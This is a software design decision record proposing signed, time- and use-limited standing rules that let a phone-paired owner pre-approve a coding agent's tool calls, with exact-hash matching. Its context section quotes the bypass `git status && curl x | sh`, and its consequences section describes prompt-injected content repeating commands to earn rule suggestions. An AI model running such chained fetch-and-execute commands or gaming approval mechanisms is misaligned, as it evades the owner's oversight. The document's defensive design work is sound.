# ADR 0018 — Standing rules amend I1

Status: Proposed
Deviates from: ROADMAP §1 I1 ("a decision made on a paired, authenticated phone and bound
to the exact request"); generalises D24
Work package: W-S1 (design), V3-S01 (owner acceptance); implemented by W-S11 / V3-S02
Builds on: D7, D13, D24, ADR 0010, ADR 0017, ADR 0024
Enforcement point: the agent, at the moment a hook asks

## Context

Approving the same harmless command many times a day teaches the owner to approve without
reading. The obvious remedy, an agent that allows what history says is fine, is the agent
granting on its own, and I1 forbids it.

"Always" (D24) already shows the way out: the human signs a rule instead of one request.
It is limited to what Claude Code's own rules can express and to where Claude Code keeps
them. A `Bash` prefix rule can be bypassed: `git status && curl x | sh` matches
`git status`.

## Decision

### The new text of I1

> Nothing runs on the user's machine because the relay said so. Every machine-touching
> action is authorised by a paired, authenticated device, either by a decision bound to the
> exact request (D7) or by a _standing rule_ that such a device signed with user
> verification, that names its machine and scope root, that the agent matches
> deterministically on structured fields, that is bounded in time and uses, and that is
> re-verified against the device's current status at each use. The agent never creates,
> widens or extends a rule on its own; the relay never carries one it can read.

I1 keeps its present text until this ADR is accepted. No rule code is written before that.

### The rule

`{rule_id, agent_device_id, tool, matcher, scope_cwd, not_before, not_after, max_uses,
issuer_principal, created_at}`, signed over its canonical hash with the checks of D7. Two
decision kinds are added: `rule_create` (user verification required) and `rule_revoke`
(none required, because it only takes trust away).

### Matching

- `Bash` matches on the hash of the exact normalised command, plus the working directory.
  There are no prefixes, globs or patterns over a shell string.
- `Read`, `Glob`, `Grep` and `Edit` may match on fields of the parsed `tool_input`, inside
  roots resolved with `realpath` (D13).
- A rule never covers: writes to `.git`, `.claude` or the agent's own configuration;
  `instruct`, `start`, `enroll`, `delegate`; a request marked high risk; a class under a
  quorum policy (ADR 0025); a requester's request (ADR 0019), unless the rule names that
  requester.

### Bounds

| Bound             | Default | Maximum |
| ----------------- | ------- | ------- |
| Lifetime          | 24 h    | 7 days  |
| Uses              | 50      | 200     |
| Rules per machine | –       | 50      |

The agent's clock decides. A call that finds no valid rule becomes an ordinary request.

### Use and end of a rule

- At every use the agent checks the signature again and checks that the issuing device is
  still paired, active and allowed to approve in that scope.
- A rule ends when it is revoked, when its device is revoked or replaced, when its bounds
  are reached, or when the real path of its scope root changes.
- Creation and every use go to the audit log (ADR 0026). Connected phones are told which
  rule answered.

### Suggestions

The agent may count past approvals and suggest a rule. A suggestion is never broader than
the inputs already approved, and it does nothing until a human signs it.

### Release

2.0 ships without standing rules. They follow in 2.1 or later, if this ADR is accepted.

## Rejected

- **A model or classifier that allows.** The content it judges can steer it, it would send
  commands off the machine, and it puts a model in the grant path.
- **Writing to Claude Code's `permissions.allow`.** The agent session can edit that file,
  and its matchers can be bypassed.
- **Shell globs.** See Context.
- **Rules from an organisation's policy bundle.** Policy only restricts (ADR 0024).
- **"Trust this agent for an hour".** The object of the signature has no bounds.

## Consequences

- Some actions run without a prompt. They stay visible on the phones and in the audit log.
- The rule store and the suggestions become targets: prompt-injected content can repeat a
  command to earn a suggestion. Exact matching and the signature limit what that buys.
- SECURITY.md needs the new I1 text in the same change that ships the first rule.
